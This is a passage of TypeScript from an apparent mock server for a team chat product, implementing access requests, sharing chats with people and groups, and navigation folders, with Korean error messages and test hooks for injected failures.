      for (const g of body.grants ?? []) {
        this.fileGrants.set(g.path, [...(this.fileGrants.get(g.path) ?? []).filter((x) => key(x) !== key(g.to)), g.to])
        this.fileGrantMeta.set(`${g.path}\u0000${key(g.to)}`, { by: g.by, at: g.at ?? now() })
        this.fileLinkOf(g.path)
      }
      for (const f of body.paused ?? []) {
        this.folderPaused.add(f)
        this.note(ownerOf(f), { kind: 'file_share', code: 'file.unshared_by_move', path: f, linkId: this.fileLinkOf(f), folder: 'paused' })
      }
      changed()
      return Response.json({ ok: true, links: Object.fromEntries([...this.fileLinks].filter(([, q]) => isFolder(q)).map(([id, q]) => [q, id])) })
    }
  }

  private installAccessRequests() {
    const h = this.handlers
    const ctxOf = (u: User, params: Record<string, string>, body?: unknown, query: Record<string, string> = {}): Ctx => ({ user: u, params, query, body, req: new Request('http://mock.local/') })
    const opens = async (kind: 'chat' | 'project', id: string, u: User) => {
      try { await (kind === 'chat' ? h.getChat! : h.getProject!)(ctxOf(u, { id }, undefined, kind === 'project' ? { manage: '1' } : {})); return true } catch { return false }
    }
    const active = (id: string | undefined) => this.users.find((u) => u.id === id && u.status === 'active' && u.role !== 'guest')
    const staff = () => this.users.filter((u) => u.status === 'active' && (u.role === 'owner' || u.role === 'admin'))
    const projectAnswerers = (p: Project) => { const c = active(p.createdBy?.id); return c ? [c.id] : staff().map((u) => u.id) }
    /** what a link's ask is about for `me` (null: unknown) */
    const targetOf = (kind: 'chat' | 'project', id: string, me: User): { kind: 'chat' | 'project'; id: string; answerers: string[] } | null => {
      if (kind === 'project') {
        const p = this.projects.find((x) => x.id === id)
        if (!p || p.inTrash) return null
        if (p.folderPath.startsWith('users/')) return { kind, id, answerers: [] }
        return { kind, id, answerers: me.role === 'owner' || me.role === 'admin' ? [] : projectAnswerers(p) }
      }
      const chat = this.chats.find((x) => x.id === id)
      if (!chat || chat.deletedAt) return null
      const shared = this.sharedChats.get(id)
      if (chat.projectId) {
        const p = this.projects.find((x) => x.id === chat.projectId)
        if (!p || p.folderPath.startsWith('users/') || !shared) return { kind, id, answerers: [] }
        return { kind: 'project', id: p.id, answerers: me.role === 'owner' || me.role === 'admin' ? [] : projectAnswerers(p) }
      }
      const owner = active(this.chatOwners.get(id) ?? shared?.by.id)
      return { kind, id, answerers: owner ? [owner.id] : [] }
    }
    const waiting = (kind: string, id: string, userId: string) => this.accessRequests.find((r) => r.kind === kind && r.targetId === id && r.userId === userId && r.state === 'pending')
    const kindOf = (k: string | undefined) => (k === 'chat' || k === 'project' ? k : fail('validation', 400, undefined, { 'params.kind': 'chat or project' }))
    h.linkAccess = async (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403, undefined, undefined, { reason: 'access_request_off' })
      const kind = kindOf(c.params.kind)
      if (await opens(kind, c.params.id!, c.user)) return { status: 'open' }
      const t = targetOf(kind, c.params.id!, c.user)
      if (!t) return { status: 'unknown' }
      const w = t.kind === kind ? waiting(t.kind, t.id, c.user.id) : undefined
      return { status: 'no_access', canAsk: t.answerers.length > 0, askedAt: w?.at ?? null }
    }
    h.requestLinkAccess = async (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403, undefined, undefined, { reason: 'access_request_off' })
      const kind = kindOf(c.params.kind)
      if (await opens(kind, c.params.id!, c.user)) return { status: 'open' }
      const t = targetOf(kind, c.params.id!, c.user) ?? fail('not_found', 404)
      if (!t.answerers.length) fail('forbidden', 403, "You can't ask for access here. Ask the person who sent the link.", undefined, { reason: 'access_request_off' })
      const w = waiting(t.kind, t.id, c.user.id)
      if (w) return { status: 'already', askedAt: w.at }
      const r = { id: uuidv7(), kind: t.kind, targetId: t.id, userId: c.user.id, note: c.body?.message ?? null, at: now(), state: 'pending' as const }
      this.accessRequests.push(r)
      for (const id of t.answerers) this.note(id, { kind: 'access_request', code: 'access.requested', requestId: r.id })
      return { status: 'sent', askedAt: r.at }
    }
    const mayAnswer = (r: MockServer['accessRequests'][number], u: User) => {
      if (r.kind === 'chat') return (this.chatOwners.get(r.targetId) ?? this.sharedChats.get(r.targetId)?.by.id) === u.id
      const p = this.projects.find((x) => x.id === r.targetId)
      return !!p && (p.createdBy?.id === u.id || u.role === 'owner' || u.role === 'admin')
    }
    h.answerAccessRequest = async (c) => {
      const r = this.accessRequests.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (!mayAnswer(r, c.user)) fail('not_found', 404)
      if (r.state !== 'pending') return { state: r.state }
      const asker = this.users.find((u) => u.id === r.userId)
      if (!asker || asker.status !== 'active') { r.state = 'closed'; return { state: 'closed' } }
      if (await opens(r.kind, r.targetId, asker)) { r.state = 'approved'; return { state: 'approved' } }
      if (c.body.answer === 'decline') {
        r.state = 'declined'
        this.note(r.userId, { kind: 'access_request', code: 'access.answered', requestId: r.id })
        return { state: 'declined' }
      }
      if (r.kind === 'chat') {
        const subjects = [...(this.peopleShared.get(r.targetId)?.subjects ?? []), { subjectType: 'user' as const, subjectId: r.userId }]
        const out = (await h.putChatAudience!(ctxOf(c.user, { id: r.targetId }, { subjects, ...(c.body.confirmKey ? { confirmKey: c.body.confirmKey } : {}) }))) as { status: string; check?: unknown; confirmKey?: string }
        if (out.status === 'confirm') return { state: 'confirm', check: out.check, confirmKey: out.confirmKey }
      } else {
        const a = (await h.getProjectAccess!(ctxOf(c.user, { id: r.targetId }))) as { participants: { subjectType: 'user' | 'group'; subjectId: string }[]; rulesHash: string }
        await h.putProjectParticipants!(ctxOf(c.user, { id: r.targetId }, { participants: [...a.participants.map((x) => ({ subjectType: x.subjectType, subjectId: x.subjectId })), { subjectType: 'user', subjectId: r.userId }], expectedHash: a.rulesHash }))
        this.note(r.userId, { kind: 'access_request', code: 'access.answered', requestId: r.id })
      }
      r.state = 'approved'
      return { state: 'approved' }
    }
    const baseItem = this.inboxItem.bind(this)
    this.inboxItem = (n) => {
      if (n.kind !== 'access_request') return baseItem(n)
      const base = { id: n.id, eventType: n.code, sourceId: n.id, code: n.code, createdAt: n.createdAt, readAt: n.readAt, chatId: null }
      const r = this.accessRequests.find((x) => x.id === n.requestId)
      const gone = { ...base, link: null, accessRequest: { kind: null, by: null, name: null, targetId: null, gone: true as const } }
      if (!r) return gone
      const nameOf = (kind: 'chat' | 'project', id: string) => (kind === 'chat' ? this.chats.find((x) => x.id === id)?.title : this.projects.find((x) => x.id === id)?.name) ?? null
      if (n.code === 'access.answered') {
        if (r.state !== 'approved' || r.kind !== 'project') return { ...base, link: null, accessRequest: { kind: null, by: null, name: null, targetId: null, state: 'declined' as const } }
        return { ...base, link: 'project' as const, accessRequest: { kind: 'project' as const, by: null, name: nameOf('project', r.targetId), targetId: r.targetId, state: 'approved' as const } }
      }
      const viewer = this.users.find((u) => u.id === n.userId)
      const may = !!viewer && mayAnswer(r, viewer)
      return { ...base, link: null, accessRequest: { kind: r.kind, by: this.users.find((u) => u.id === r.userId)?.name ?? null, name: nameOf(r.kind, r.targetId), targetId: r.targetId, ...(r.note ? { note: r.note } : {}), requestId: r.id, state: r.state, ...(may && r.state === 'pending' ? { canAnswer: true as const } : {}) } }
    }
    const baseReset = this.reset.bind(this)
    this.reset = (o) => { this.accessRequests = []; baseReset(o) }
  }

  private installPeopleShared() {
    const h = this.handlers
    const over = (name: ApiName, fn: (c: Ctx, base: Handler) => unknown) => {
      const base = h[name]!
      h[name] = (c) => fn(c, base)
    }
    const key = (s: readonly { subjectType: string; subjectId: string }[]) => s.map((x) => `${x.subjectType}:${x.subjectId}`).sort().join(',')
    const chatOf = (id: string) => this.chats.find((x) => x.id === id) ?? fail('not_found', 404)
    const inIt = (chatId: string, u: User) => this.peopleAudience(chatId).includes(u.id)

    const baseView = this.sharedView.bind(this)
    this.sharedView = (chat, viewer) => {
      const ps = this.peopleShared.get(chat.id)
      if (!ps) return baseView(chat, viewer)
      const s = this.sharedChats.get(chat.id)!
      const aud = this.peopleAudience(chat.id)
      if (!aud.includes(viewer.id)) return null
      const creator = s.by.id === viewer.id
      // a group in it: how many see it only for its creator and admins (S8)
      const hidden = ps.subjects.some((x) => x.subjectType === 'group') && !creator && viewer.role === 'member'
      const { waiting: _w, unseen: _u, shared: _s, ...rest } = chat
      const runner = s.runner && s.runner !== viewer.id ? this.users.find((u) => u.id === s.runner) : undefined
      return {
        ...rest,
        ...(s.runner === viewer.id && s.waiting ? { waiting: true as const } : {}),
        ...(runner && s.waiting ? { waitsFor: runner.name } : {}),
        ...(chat.unseen && creator ? { unseen: true as const } : {}),
        shared: {
          kind: 'people' as const, by: s.by, audience: hidden ? 0 : aud.length, ...(hidden ? { audienceHidden: true as const } : {}),
          answering: runner ? { name: runner.name, ...(s.waiting ? { waiting: true as const } : {}) } : null,
          ...this.othersWaiting(chat.id, viewer.id),
          mine: true, canDelete: creator, canUpload: !this.allConfidential,
        },
      }
    }
    const baseReset = this.reset.bind(this)
    this.reset = (o) => {
      this.peopleShared = new Map()
      this.peopleHidden = new Set()
      this.peoplePast = new Map()
      this.peopleConfirm = null
      this.peopleFail = 0
      this.peopleNotCopied = 0
      baseReset(o)
    }
    // a people-shared chat's chat.updated without the chat (deleted, purged): to everyone who sees it
    const basePublish = this.publish.bind(this)
    this.publish = (ev) => {
      const chatId = (ev.data as { chatId?: unknown }).chatId
      if (ev.type === 'chat.updated' && typeof chatId === 'string' && this.peopleShared.has(chatId) && !ev.data.chat) {
        const aud = this.peopleAudience(chatId)
        return this.sharedSend((uid) => (aud.includes(uid) ? ev : null))
      }
      return basePublish(ev)
    }
    const baseControl = this.testControl.bind(this)
    this.testControl = async (p, req) => {
      if (p !== '/__test/chat-share') return baseControl(p, req)
      const body = (await req.json().catch(() => ({}))) as { confirm?: MockServer['peopleConfirm']; fail?: number; filesNotCopied?: number; previewFail?: number }
      if (body.previewFail !== undefined) this.peoplePreviewFail = body.previewFail
      if (body.confirm !== undefined) this.peopleConfirm = body.confirm
      if (body.filesNotCopied !== undefined) this.peopleNotCopied = body.filesNotCopied
      if (body.fail !== undefined) this.peopleFail = body.fail
      return Response.json({ ok: true })
    }

    // my lists leave out what I hid (a search still finds it)
    over('listChats', (c, base) => {
      const out = base(c) as { items: Chat[]; nextCursor: string | null }
      if (c.query.q?.trim()) return out
      return { ...out, items: out.items.filter((x) => !this.peopleHidden.has(`${c.user.id}:${x.id}`)) }
    })
    // opening it brings it back (POST /api/chats/:id/seen)
    over('markChatSeen', (c, base) => {
      const out = base(c)
      const k = `${c.user.id}:${c.params.id}`
      if (this.peopleShared.has(c.params.id!) && this.peopleHidden.delete(k)) {
        const v = this.sharedView(chatOf(c.params.id!), c.user)
        if (v) this.sharedSend((uid) => (uid === c.user.id ? { type: 'chat.updated', data: { chatId: v.id, change: 'updated', chat: { ...v, shared: { ...v.shared!, ...this.sharedPeople(v.id, uid) } } } } : null))
      }
      return out
    })
    // never into a project (409 shared_chat_move, in its own words)
    over('updateChat', (c, base) => {
      if (this.peopleShared.has(c.params.id!) && c.body.projectId !== undefined && c.body.projectId !== chatOf(c.params.id!).projectId) {
        if (!inIt(c.params.id!, c.user)) fail('not_found', 404)
        fail('conflict', 409, CHAT_TEXT.chatShareMovePeople?.ko ?? '공유한 채팅은 프로젝트로 옮길 수 없어요.', { 'body.projectId': 'shared_chat_move' }, { reason: 'shared_chat_move' })
      }
      return base(c)
    })

    const rowsOf = (chatId: string, viewer: User) => {
      const ps = this.peopleShared.get(chatId)!
      const s = this.sharedChats.get(chatId)!
      const full = s.by.id === viewer.id || viewer.role !== 'member'
      return ps.subjects.flatMap((x): ChatAudience['subjects'] => {
        if (x.subjectType === 'user') {
          const u = this.users.find((y) => y.id === x.subjectId)
          const inGroups = full ? ps.subjects.filter((g) => g.subjectType === 'group' && (viewer.role !== 'member' || !!this.groups.find((y) => y.id === g.subjectId)?.memberIds.includes(viewer.id)) && !!this.groups.find((y) => y.id === g.subjectId)?.memberIds.includes(x.subjectId)).map((g) => g.subjectId) : []
          return u ? [{ subjectType: 'user' as const, subjectId: u.id, name: u.name, ...(inGroups.length ? { inGroups } : {}) }] : []
        }
        const g = this.groups.find((y) => y.id === x.subjectId)
        if (!g) return []
        const members = g.memberIds.filter((id) => this.users.some((u) => u.id === id && u.status === 'active')).length
        return [{ subjectType: 'group' as const, subjectId: g.id, name: g.name, ...(full ? { members } : {}), ...(g.memberIds.includes(viewer.id) ? { mine: true as const } : {}) }]
      })
    }
    const audienceOf = (chat: Chat, viewer: User): ChatAudience => {
      const s = this.sharedChats.get(chat.id)
      const ownerId = s?.by.id ?? this.chatOwners.get(chat.id) ?? viewer.id
      const owner = this.users.find((u) => u.id === ownerId)
      const by = { id: ownerId, name: owner?.name ?? ownerId }
      // a side chat: its room, the only people it can be shared with
      const people = chat.sideRoomId ? this.sideRoomPeople(chat.sideRoomId) : null
      const roomRow = chat.sideRoomId ? this.rooms.find((r) => r.id === chat.sideRoomId) : undefined
      const room = people && roomRow ? { room: { id: roomRow.id, name: roomRow.name ?? '', members: people.length, shared: !!this.peopleShared.get(chat.id)?.room } } : {}
      if (!this.peopleShared.has(chat.id)) {
        if (s) return { kind: 'project', canEdit: false, by, subjects: [] }
        return { kind: 'private', canEdit: ownerId === viewer.id && !chat.projectId && (!chat.sideRoomId || !!people), by, subjects: [], ...room }
      }
      const groups = this.peopleShared.get(chat.id)!.subjects.some((x) => x.subjectType === 'group')
      const full = ownerId === viewer.id || viewer.role !== 'member'
      return { kind: 'people', canEdit: ownerId === viewer.id, by, subjects: rowsOf(chat.id, viewer), ...(!groups || full ? { count: this.peopleAudience(chat.id).length } : {}), ...room }
    }
    /** the chat as `u` may see it here: anyone else gets the 404 of a missing chat */
    const sees = (chatId: string, u: User): Chat => {
      const chat = chatOf(chatId)
      if (chat.deletedAt) fail('not_found', 404)
      if (this.peopleShared.has(chatId)) { if (!inIt(chatId, u)) fail('not_found', 404); return chat }
      const s = this.sharedChats.get(chatId)
      if (s) { if (!this.sharedView(chat, u)) fail('not_found', 404); return chat }
      if ((this.chatOwners.get(chatId) ?? u.id) !== u.id) fail('not_found', 404)
      return chat
    }
    h.getChatAudience = (c) => audienceOf(sees(c.params.id!, c.user), c.user)
    // someone who was one of its people and does not see it now: the 404 says why (server/src/chat/shared.ts chatFor)
    for (const name of ['getChat', 'listMessages'] as const) {
      over(name, (c, base) => {
        try { return base(c) } catch (e) {
          const chat = this.chats.find((x) => x.id === c.params.id)
          const was = !!chat && !chat.deletedAt && !chat.projectId && (this.chatOwners.get(chat.id) ?? this.sharedChats.get(chat.id)?.by.id) !== c.user.id && !!this.peoplePast.get(chat.id)?.has(c.user.id)
          if (e instanceof Fail && e.status === 404 && was) fail('not_found', 404, '이 채팅은 더 이상 나와 공유되어 있지 않아요.', undefined, { reason: 'no_longer_shared' })
          throw e
        }
      })
    }
    // the save and its dry run (the Share dialog's preview, QA TC-3092): one body, `dry` returns the check and its key
    const putOrPreview = (c: Ctx & { body: { subjects: unknown[]; confirmKey?: string; room?: boolean } }, dry: boolean): unknown => {
      const chat = sees(c.params.id!, c.user)
      const no = (status: number, reason: string, message: string): never => fail(status === 400 ? 'validation' : 'conflict', status, message, undefined, { reason })
      const s = this.sharedChats.get(chat.id)
      const ownerId = s?.by.id ?? this.chatOwners.get(chat.id) ?? c.user.id
      if (ownerId !== c.user.id) fail('forbidden', 403, '이 채팅을 볼 수 있는 사람은 채팅을 시작한 사람만 바꿀 수 있어요.', undefined, { reason: 'chat_share_creator_only' })
      if (chat.projectId) {
        const p = this.projects.find((x) => x.id === chat.projectId)
        if (p?.folderPath.startsWith('users/')) no(409, 'project_personal', '개인 프로젝트의 채팅은 나만 봐요. 다른 사람과 공유하려면 채팅을 프로젝트 밖으로 옮겨 주세요.')
        no(409, 'share_people_in_project', '프로젝트에 있는 채팅은 프로젝트 멤버와 공유돼요.')
      }
      if (c.body.room && !chat.sideRoomId) no(400, 'room_only_side_chat', '대화의 사람에게 공유는 대화 옆에서 연 채팅만 할 수 있어요.')
      if (chat.sideRoomId) {
        // a side chat: its room's people only (server/src/chat/people-share.ts room mode)
        if ((c.body.subjects as unknown[]).length) no(409, 'side_chat', '대화 옆에서 연 채팅은 그 대화의 사람에게만 공유할 수 있어요.')
        const ps0 = this.peopleShared.get(chat.id)
        const people = this.sideRoomPeople(chat.sideRoomId)
        if (c.body.room) {
          if (!people) no(409, 'side_chat_room_gone', '이 옆 채팅의 대화에 더 이상 있지 않아서 그 대화의 사람에게 공유할 수 없어요.')
          if (ps0?.room) return dry ? { check: { added: 0, memoryAnswers: 0, fileAnswers: 0, accountAnswers: 0, places: [], otherPlaces: false, roomsUnseen: false, unchecked: 0 }, previewKey: '' } : { status: 'saved', chat: this.sharedView(chat, c.user)!, audience: audienceOf(chat, c.user) }
          if (this.allConfidential || chat.confidential) no(409, 'safe_ops', '팀의 보안 설정 때문에 지금은 채팅을 새로 공유할 수 없어요.')
          const gained = people!.filter((id) => id !== c.user.id)
          const ask = this.peopleConfirm ?? {}
          const check = { added: gained.length, memoryAnswers: ask.memoryAnswers ?? 0, fileAnswers: ask.fileAnswers ?? 0, accountAnswers: ask.accountAnswers ?? 0, places: ask.places ?? [], otherPlaces: false, roomsUnseen: !!ask.roomsUnseen, unchecked: ask.unchecked ?? 0 }
          const k = `room:${chat.sideRoomId}`
          if (dry) return { check, previewKey: gained.length ? k : '' }
          if (gained.length && c.body.confirmKey !== k) return { status: 'confirm', check, confirmKey: k, reason: c.body.confirmKey === undefined ? 'unchecked' as const : 'changed' as const }
          this.sharedChats.set(chat.id, { by: { id: c.user.id, name: c.user.name }, projectId: '', runner: null, waiting: false })
          this.peopleShared.set(chat.id, { subjects: [], room: chat.sideRoomId })
          const past = this.peoplePast.get(chat.id) ?? new Set<string>()
          for (const id of gained) past.add(id)
          this.peoplePast.set(chat.id, past)
          this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } })
          return { status: 'saved', chat: this.sharedView(chat, c.user)!, audience: audienceOf(chat, c.user) }
        }
        if (!ps0) no(409, 'side_chat', '대화 옆에서 연 채팅은 그 대화의 사람에게만 공유할 수 있어요.')
        if (dry) return { check: { added: 0, memoryAnswers: 0, fileAnswers: 0, accountAnswers: 0, places: [], otherPlaces: false, roomsUnseen: false, unchecked: 0 }, previewKey: '' }
        const lost = this.peopleAudience(chat.id).filter((id) => id !== c.user.id)
        for (const id of lost) this.sharedSend((uid) => (uid === id ? { type: 'chat.updated', data: { chatId: chat.id, change: 'deleted', chat: null } } : null))
        this.peopleShared.delete(chat.id)
        this.sharedChats.delete(chat.id)
        this.sharedSend((uid) => (uid === c.user.id ? { type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } } : null))
        return { status: 'saved', chat, audience: audienceOf(chat, c.user) }
      }
      const wanted = (c.body.subjects as { subjectType: 'user' | 'group'; subjectId: string }[]).filter((x, i, all) => !(x.subjectType === 'user' && x.subjectId === c.user.id) && all.findIndex((y) => y.subjectType === x.subjectType && y.subjectId === x.subjectId) === i)
      if (wanted.length > 100) no(400, 'audience_full', '채팅 하나는 사람과 부서를 합쳐 100개까지 공유할 수 있어요. 먼저 몇 개를 빼 주세요.')
      const ps = this.peopleShared.get(chat.id)
      const before = ps?.subjects ?? []
      const added = wanted.filter((x) => !before.some((y) => y.subjectType === x.subjectType && y.subjectId === x.subjectId))
      const removed = before.filter((x) => !wanted.some((y) => y.subjectType === x.subjectType && y.subjectId === x.subjectId))
      if (dry && !added.length && !removed.length) return { check: { added: 0, memoryAnswers: 0, fileAnswers: 0, accountAnswers: 0, places: [], otherPlaces: false, roomsUnseen: false, unchecked: 0 }, previewKey: '' }
      if (!added.length && !removed.length) {
        if (!ps) no(400, 'needs_people', '이 채팅을 공유할 사람이나 부서를 하나 이상 골라 주세요.')
        return { status: 'saved', chat: this.sharedView(chat, c.user)!, audience: audienceOf(chat, c.user) }
      }
      if (added.length && (this.allConfidential || chat.confidential)) no(409, 'safe_ops', '팀의 보안 설정 때문에 지금은 채팅을 새로 공유할 수 없어요.')
      // (a running answer goes on: the press shares, server/src/chat/people-share.ts)
      for (const x of added) {
        const ok = x.subjectType === 'user' ? this.users.some((u) => u.id === x.subjectId && u.status === 'active') : this.groups.some((g) => g.id === x.subjectId && (c.user.role !== 'member' || g.memberIds.includes(c.user.id)))
        if (!ok) no(400, 'unknown_subject', '고른 사람 중 팀에 없는 사람이 있거나, 고를 수 없는 부서가 있어요. 다시 골라 주세요.')
      }
      if (dry && this.peoplePreviewFail > 0) { this.peoplePreviewFail--; fail('unavailable', 503, 'preview failed on purpose') }
      if (!dry && this.peopleFail > 0) { this.peopleFail--; fail('internal', 500, 'save failed on purpose') }
      const was = new Set(ps ? this.peopleAudience(chat.id) : [c.user.id])
      const resolve = (subjects: typeof wanted) => {
        const out = new Set([c.user.id])
        for (const x of subjects) {
          if (x.subjectType === 'user') out.add(x.subjectId)
          else for (const id of this.groups.find((g) => g.id === x.subjectId)?.memberIds ?? []) out.add(id)
        }
        return [...out].filter((id) => this.users.some((u) => u.id === id && u.status === 'active'))
      }
      const after = resolve(wanted)
      const gained = after.filter((id) => !was.has(id))
      const lost = [...was].filter((id) => !after.includes(id))
      // taken out by name, still in through a group listed (QA TC-2264)
      const afterGroups = wanted.filter((x) => x.subjectType === 'group').map((x) => this.groups.find((g) => g.id === x.subjectId)).filter((g): g is NonNullable<typeof g> => !!g)
      const keptThrough = removed.filter((x) => x.subjectType === 'user' && after.includes(x.subjectId)).map((x) => ({
        name: this.users.find((u) => u.id === x.subjectId)?.name ?? '',
        groups: afterGroups.filter((g) => g.memberIds.includes(x.subjectId) && (c.user.role !== 'member' || g.memberIds.includes(c.user.id))).map((g) => g.name),
      })).filter((k) => k.groups.length)
      const k = `ok:${key(wanted)}`
      const ask = this.peopleConfirm ?? {}
      const check = { added: gained.length, memoryAnswers: ask.memoryAnswers ?? 0, fileAnswers: ask.fileAnswers ?? 0, accountAnswers: ask.accountAnswers ?? 0, places: ask.places ?? [], otherPlaces: false, roomsUnseen: !!ask.roomsUnseen, unchecked: ask.unchecked ?? 0, ...(!ps && ask.earlierFiles ? { earlierFiles: ask.earlierFiles } : {}) }
      if (dry) return { check, previewKey: gained.length ? k : '' }
      // (the press shares: no key for adds since docs/decisions/20261210-answer-share-just-sends.md)
      // who saw it, before or after (never its creator)
      const past = this.peoplePast.get(chat.id) ?? new Set<string>()
      for (const id of [...was, ...after]) if (id !== c.user.id) past.add(id)
      this.peoplePast.set(chat.id, past)
      // the people who lose it hear it is gone (its id alone), before the rows change
      for (const id of lost) this.sharedSend((uid) => (uid === id ? { type: 'chat.updated', data: { chatId: chat.id, change: 'deleted', chat: null } } : null))
      if (!wanted.length) {
        this.peopleShared.delete(chat.id)
        this.sharedChats.delete(chat.id)
        for (const k2 of [...this.peopleHidden]) if (k2.endsWith(`:${chat.id}`)) this.peopleHidden.delete(k2)
        this.sharedSend((uid) => (uid === c.user.id ? { type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } } : null))
        return { status: 'saved', chat, audience: audienceOf(chat, c.user) }
      }
      if (!ps) this.sharedChats.set(chat.id, { by: { id: c.user.id, name: c.user.name }, projectId: '', runner: null, waiting: false })
      this.peopleShared.set(chat.id, { subjects: wanted })
      for (const id of lost) this.peopleHidden.delete(`${id}:${chat.id}`)
      const named = new Set(added.filter((x) => x.subjectType === 'user').map((x) => x.subjectId))
      for (const id of gained) this.note(id, { kind: 'chat_shared', chatId: chat.id, byId: c.user.id, named: named.has(id) })
      this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } })
      const notCopied = !ps ? this.peopleNotCopied : 0
      if (!ps) this.peopleNotCopied = 0
      return { status: 'saved', chat: this.sharedView(chat, c.user)!, audience: audienceOf(chat, c.user), ...(notCopied ? { filesNotCopied: notCopied } : {}), ...(keptThrough.length ? { keptThrough } : {}) }
    }
    h.putChatAudience = (c) => putOrPreview(c, false) as never
    h.previewChatAudience = (c) => putOrPreview(c, true) as never
    const hide = (c: Ctx, on: boolean) => {
      const chat = sees(c.params.id!, c.user)
      const s = this.sharedChats.get(chat.id)
      if (!this.peopleShared.has(chat.id) || s?.by.id === c.user.id) fail('validation', 400, '내가 시작한 채팅은 목록에서 숨길 수 없어요.', undefined, { reason: 'chat_hide_creator' })
      const k = `${c.user.id}:${chat.id}`
      if (on) this.peopleHidden.add(k)
      else this.peopleHidden.delete(k)
      const v = this.sharedView(chat, c.user)!
      this.sharedSend((uid) => (uid === c.user.id ? { type: 'chat.updated', data: { chatId: chat.id, change: on ? 'deleted' : 'updated', chat: on ? null : { ...v, shared: { ...v.shared!, ...this.sharedPeople(v.id, uid) } } } } : null))
      return v
    }
    h.hideChat = (c) => hide(c, true)
    h.unhideChat = (c) => hide(c, false)
    // "Leave this chat" (server/src/chat/people-share.ts leaveChat): by name only; the creator can't
    h.leaveChat = (c) => {
      const chat = sees(c.params.id!, c.user)
      const ps = this.peopleShared.get(chat.id)
      if (!ps || this.sharedChats.get(chat.id)?.by.id === c.user.id) return fail('validation', 400, '직접 시작한 채팅에서는 나갈 수 없어요.', undefined, { reason: 'chat_leave_creator' })
      // in it through a listed group only: the group is the creator's to take out
      if (!ps.subjects.some((x) => x.subjectType === 'user' && x.subjectId === c.user.id)) return fail('conflict', 409, '부서를 통해 이 채팅에 들어와 있어요.', undefined, { reason: 'chat_leave_group' })
      this.sharedSend((uid) => (uid === c.user.id ? { type: 'chat.updated', data: { chatId: chat.id, change: 'deleted', chat: null } } : null))
      ps.subjects = ps.subjects.filter((x) => !(x.subjectType === 'user' && x.subjectId === c.user.id))
      this.peopleHidden.delete(`${c.user.id}:${chat.id}`)
      return { ok: true as const }
    }
    // the delete-account dialog's count: the person's people-shared chats someone else sees
    h.userSharedChats = (c) => ({ sharedChats: [...this.peopleShared.entries()].filter(([id, ps]) => this.sharedChats.get(id)?.by.id === c.params.id && ps.subjects.length > 0).length })
    // the widening list with a chat as its target: its creator only; POST /__test/widening's items
    over('wideningAnswers', (c, base) => {
      const target = c.body.target as { kind: string; chatId?: string }
      if (target.kind !== 'chat') return base(c)
      const chat = sees(target.chatId!, c.user)
      if ((this.sharedChats.get(chat.id)?.by.id ?? this.chatOwners.get(chat.id)) !== c.user.id) fail('forbidden', 403, undefined, undefined, { reason: 'widening_not_allowed' })
      const all = this.widening ?? []
      const at = c.body.cursor ? Number(c.body.cursor) : 0
      const n = c.body.limit ?? 20
      return { total: all.length, totalCapped: false, items: all.slice(at, at + n), nextCursor: at + n < all.length ? String(at + n) : null }
    })
  }

  private installNavFolders() {
    const h = this.handlers
    const over = (name: ApiName, fn: (c: Ctx, base: Handler) => unknown) => {
      const base = h[name]!
      h[name] = (c) => fn(c, base)
    }
    const baseReset = this.reset.bind(this)
    this.reset = (o) => {
      this.navFolders = []
      this.navItems = new Map()
      baseReset(o)
    }
    const mine = (c: Ctx, kind?: 'chats' | 'rooms') => this.navFolders.filter((f) => f.userId === c.user.id && (!kind || f.kind === kind)).sort((a, b) => a.position - b.position)
    const folderOf = (c: Ctx, id: string) => this.navFolders.find((f) => f.id === id && f.userId === c.user.id) ?? fail('not_found', 404)
    const key = (userId: string, id: string) => `${userId}:${id}`
    const withFolder = <X extends { id: string }>(userId: string, x: X): X & { folderId?: string } => {
      const f = this.navItems.get(key(userId, x.id))
      const { folderId: _, ...rest } = x as X & { folderId?: string }
      return (f ? { ...rest, folderId: f } : rest) as X & { folderId?: string }
    }
    // a chat of my history (the viewer's own list, server/src/chat/history-list.ts): a project chat and one shared with me
    // too (owner 2026-11-22); never a room's side chat
    const history = (c: Ctx) => new Set((h.listChats!({ ...c, query: {} }) as { items: Chat[] }).items.filter((x) => !x.deletedAt).map((x) => x.id))
    const fileable = (x: Chat) => !x.deletedAt && !x.sideRoomId
    const inFolder = (c: Ctx, f: { id: string; kind: string }) => {
      if (f.kind !== 'chats') return this.rooms.filter((r) => !r.hidden && this.navItems.get(key(c.user.id, r.id)) === f.id)
      const seen = history(c)
      return this.chats.filter((x) => fileable(x) && seen.has(x.id) && this.navItems.get(key(c.user.id, x.id)) === f.id)
    }
    const newest = (list: Chat[]) => [...list].sort((a, b) => b.updatedAt.localeCompare(a.updatedAt) || b.id.localeCompare(a.id))
    const out = (c: Ctx, f: (typeof this.navFolders)[number]) => {
      const items = f.kind === 'chats' ? newest(inFolder(c, f) as Chat[]) : inFolder(c, f)
      return { id: f.id, kind: f.kind, name: f.name, position: f.position, count: items.length, top: f.kind === 'chats' ? (items as Chat[]).filter((x) => !x.pinnedAt).slice(0, 3).map((x) => withFolder(c.user.id, x)) : [] }
    }
    const changed = (c: Ctx, kind: 'chats' | 'rooms') => this.sharedSend((uid) => (uid === c.user.id ? { type: 'navFolders.changed', data: { kind } } : null))
    const renumber = (c: Ctx, kind: 'chats' | 'rooms') => mine(c, kind).forEach((f, i) => (f.position = i))
    const nameKey = (s: string) => s.normalize('NFC').trim().toLowerCase()
    const checkName = (c: Ctx, kind: 'chats' | 'rooms', name: string, except?: string) => {
      const n = String(name ?? '').normalize('NFC').trim()
      if (!n || [...n].length > 40) fail('validation', 400, undefined, { 'body.name': 'invalid' })
      if (mine(c, kind).some((f) => f.id !== except && nameKey(f.name) === nameKey(n))) fail('conflict', 409, '이미 같은 이름의 폴더가 있어요.', { 'body.name': 'nav_folder_name_taken' }, { reason: 'nav_folder_name_taken' })
      return n
    }

    h.listNavFolders = (c) => ({ items: mine(c).map((f) => out(c, f)) })
    h.createNavFolder = (c) => {
      const kind = c.body.kind as 'chats' | 'rooms'
      if (mine(c, kind).length >= 30) fail('conflict', 409, '폴더는 30개까지 만들 수 있어요.', undefined, { reason: 'nav_folders_full' })
      const f = { id: uuidv7(), userId: c.user.id, kind, name: checkName(c, kind, c.body.name), position: mine(c, kind).length }
      this.navFolders.push(f)
